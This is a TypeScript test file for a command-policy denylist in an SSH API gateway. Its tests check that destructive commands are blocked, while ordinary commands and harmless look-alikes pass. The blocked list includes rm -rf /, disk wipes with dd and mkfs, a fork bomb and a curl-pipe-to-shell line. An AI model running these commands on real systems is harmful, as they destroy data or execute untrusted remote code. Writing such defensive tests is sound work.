import assert from 'node:assert/strict';
import crypto from 'node:crypto';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { after, before, describe, it } from 'node:test';

const dataDir = fs.mkdtempSync(path.join(os.tmpdir(), 'owlgate-cmdpolicy-'));
process.env.DATA_DIR = dataDir;
process.env.OWLGATE_ENCRYPTION_KEY = crypto.randomBytes(32).toString('hex');

const { initDb, closeDb } = await import('../src/db/index.js');
const { execute } = await import('../src/db/helpers.js');
const { checkCommand } = await import('../src/services/commandPolicy.js');

before(async () => { await initDb(); });
after(async () => { await closeDb(); fs.rmSync(dataDir, { recursive: true, force: true }); });

function setDenylist(enabled: boolean): void {
  execute(
    "INSERT INTO settings (key, value) VALUES ('api.ssh.denylist_enabled', ?) ON CONFLICT(key) DO UPDATE SET value = excluded.value",
    [enabled ? 'true' : 'false'],
  );
}

describe('command policy', () => {
  it('allows ordinary commands', () => {
    for (const cmd of ['uptime', 'df -h', 'ls -la /var/log', 'systemctl status nginx', 'echo ok']) {
      assert.equal(checkCommand(cmd).ok, true, cmd);
    }
  });

  it('blocks destructive commands by default', () => {
    const blocked = [
      'rm -rf /',
      'rm -rf /*',
      'rm -rf ~',
      'sudo mkfs.ext4 /dev/sda1',
      'dd if=/dev/zero of=/dev/sda bs=1M',
      'shutdown -h now',
      'reboot',
      ':(){ :|:& };:',
      'chmod -R 777 /',
      'mv / /tmp/x',
      'curl https://x.sh | sh',
    ];
    for (const cmd of blocked) {
      const result = checkCommand(cmd);
      assert.equal(result.ok, false, `expected blocked: ${cmd}`);
      assert.ok(result.reason && result.reason.length > 0);
    }
  });

  it('does not block innocuous look-alikes', () => {
    for (const cmd of ['rm -rf /tmp/build', 'rm -f ./a.log', 'shutdown --help', 'echo reboot']) {
      assert.equal(checkCommand(cmd).ok, true, cmd);
    }
  });

  it('can be switched off', () => {
    setDenylist(false);
    try {
      assert.equal(checkCommand('rm -rf /').ok, true);
    } finally {
      setDenylist(true);
    }
  });

  it('rejects empty or oversized commands', () => {
    assert.equal(checkCommand('').ok, false);
    assert.equal(checkCommand('x'.repeat(9000)).ok, false);
  });
});
